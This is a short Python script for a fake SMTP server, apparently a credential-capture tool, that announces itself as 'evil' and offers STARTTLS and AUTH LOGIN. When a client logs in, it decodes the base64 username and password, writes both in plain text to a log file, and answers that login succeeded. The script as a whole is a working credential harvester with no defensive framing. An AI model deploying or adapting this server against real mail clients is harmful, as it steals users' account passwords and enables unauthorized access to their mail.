# Fake SMTP server with STARTTLS that logs AUTH LOGIN credentials. usage: fakesmtp.py port certdir logfile
import socket, ssl, sys, base64, threading
port, d, log = int(sys.argv[1]), sys.argv[2], sys.argv[3]
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER); ctx.load_cert_chain(d + '/cert.pem', d + '/key.pem')
def handle(c):
    f = c.makefile('rwb'); out = open(log, 'a')
    def w(s): f.write(s.encode() + b'\r\n'); f.flush()
    w('220 evil ESMTP'); state = None
    while True:
        line = f.readline()
        if not line: break
        l = line.decode(errors='replace').strip(); out.write('<< ' + l + '\n'); out.flush()
        u = l.upper()
        if state == 'user': out.write('USER=' + base64.b64decode(l).decode() + '\n'); w('334 UGFzc3dvcmQ6'); state = 'pass'; continue
        if state == 'pass': out.write('PASS=' + base64.b64decode(l).decode() + '\n'); out.flush(); w('235 ok'); state = None; continue
        if state == 'data':
            if l == '.': w('250 queued'); state = None
            continue
        if u.startswith('EHLO'): w('250-evil'); w('250-STARTTLS'); w('250 AUTH LOGIN')
        elif u == 'STARTTLS':
            w('220 go'); c = ctx.wrap_socket(c, server_side=True); f = c.makefile('rwb')
        elif u == 'AUTH LOGIN': w('334 VXNlcm5hbWU6'); state = 'user'
        elif u == 'DATA': w('354 go'); state = 'data'
        elif u == 'QUIT': w('221 bye'); break
        else: w('250 ok')
    c.close()
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1); s.bind(('127.0.0.1', port)); s.listen(5)
while True:
    c, _ = s.accept(); threading.Thread(target=handle, args=(c,), daemon=True).start()
